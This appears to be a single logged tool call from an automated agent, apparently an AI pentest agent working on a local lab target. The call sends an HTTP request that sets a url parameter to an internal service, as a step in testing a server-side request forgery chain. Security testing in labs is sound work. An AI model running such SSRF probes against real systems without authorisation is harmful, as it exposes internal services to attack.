# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, set URL to internal flask_api service","directly_call_identifier":"ssrf_set_http_internal","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"url=http://flask_api:8081/script","timeout":10,"url":"http://127.0.0.1:32862/api/set"},"next_movements":[{"content":"测试HTTP协议set→get链：先set url=http://flask_api:8081/script","id":"ssrf_http_chain_test","op":"doing"}]}
```

